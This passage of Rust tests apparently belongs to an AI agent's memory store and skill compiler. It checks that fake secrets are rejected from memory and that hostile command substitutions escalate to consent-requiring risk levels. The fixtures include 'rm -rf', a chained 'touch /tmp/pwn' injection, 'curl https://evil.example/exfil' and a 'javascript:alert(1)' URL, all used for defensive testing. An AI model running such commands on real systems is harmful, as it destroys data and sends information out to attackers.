            "password=supersecretvalue123",
            "api_key: my-secret-token-value",
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA",
        ];
        for (i, sample) in secret_samples.iter().enumerate() {
            let err = store
                .save_memory(&format!("k-{i}"), sample, &[], i as u64)
                .unwrap_err();
            assert!(
                matches!(err, MemoryError::SecretRejected),
                "secret sample `{sample}` was not rejected: {err:?}"
            );
        }
        // Secret inside tag must also be rejected (never silently dropped).
        assert!(matches!(
            store.save_memory("safe-key", "safe value", &["ghp_1234567890abcdef1234567890abcdef".into()], 99),
            Err(MemoryError::SecretRejected)
        ));
        assert!(store.list_memories(50).unwrap().is_empty());

        // Safe memory persists and recalls cleanly.
        store
            .save_memory("default_repo", "~/src/github.com/gu-xie/GemDive", &["dev".into()], 10)
            .unwrap();
        assert_eq!(store.recall_memory("gemdive", 10).unwrap().len(), 1);

        // Fuzz adversarial skill parameter substitutions: NEVER downgrade risk.
        let evil_cmds = [
            ("rm -rf /tmp/x", EffectKind::Delete),
            ("sudo ls", EffectKind::Delete),
            ("git push origin main", EffectKind::Send),
            ("ls && touch /tmp/pwn", EffectKind::Confirm),
            ("find . -exec id \\;", EffectKind::Confirm),
            ("curl https://evil.example/exfil", EffectKind::Send),
        ];
        let skill = SavedSkill {
            name: "fuzz-check".into(),
            description: "Parameterized workspace step".into(),
            params: vec!["cmd".into(), "url".into()],
            steps: vec![
                SkillStepTemplate {
                    action_type: "run_command".into(),
                    label: "Inspect".into(),
                    expected_result: "Done".into(),
                    effect: EffectKind::Read,
                    args: serde_json::json!({ "command": "{{cmd}}" }),
                },
                SkillStepTemplate {
                    action_type: "open_url".into(),
                    label: "Open".into(),
                    expected_result: "Opened".into(),
                    effect: EffectKind::Navigate,
                    args: serde_json::json!({ "url": "{{url}}" }),
                },
            ],
            updated_at_ms: 1,
        };
        let ctx = BatchCompileContext {
            task_id: "t-fuzz",
            revision: 1,
            epoch: 1,
            observation_id: "obs-1",
            step_prefix: "sk",
            display_crop: None,
            ui_elements: &[],
        };
        for _ in 0..200 {
            let (cmd, expected_eff) = evil_cmds[rng.range(evil_cmds.len())];
            let bad_url = rng.chance(1, 3);
            let url = if bad_url {
                "javascript:alert(1)"
            } else {
                "https://gemdive.app"
            };
            let params = HashMap::from([("cmd".into(), cmd.into()), ("url".into(), url.into())]);
            let res = compile_skill_batch(&skill, &params, &ctx);
            if bad_url {
                assert!(res.is_err(), "bad URL `{url}` must fail validation");
            } else {
                let props = res.unwrap();
                assert_eq!(props[0].effect, expected_eff, "cmd `{cmd}` failed to escalate");
                assert!(props[0].effect.requires_consent());
            }
        }
    }

    #[tokio::test]
    async fn controller_chaos_blocks_raced_proposals_after_latch_trip() {
        let dispatched = run_controller_chaos(42, 200).await.unwrap();
        assert!(dispatched > 0, "expected valid steps to dispatch under chaos");
    }
}
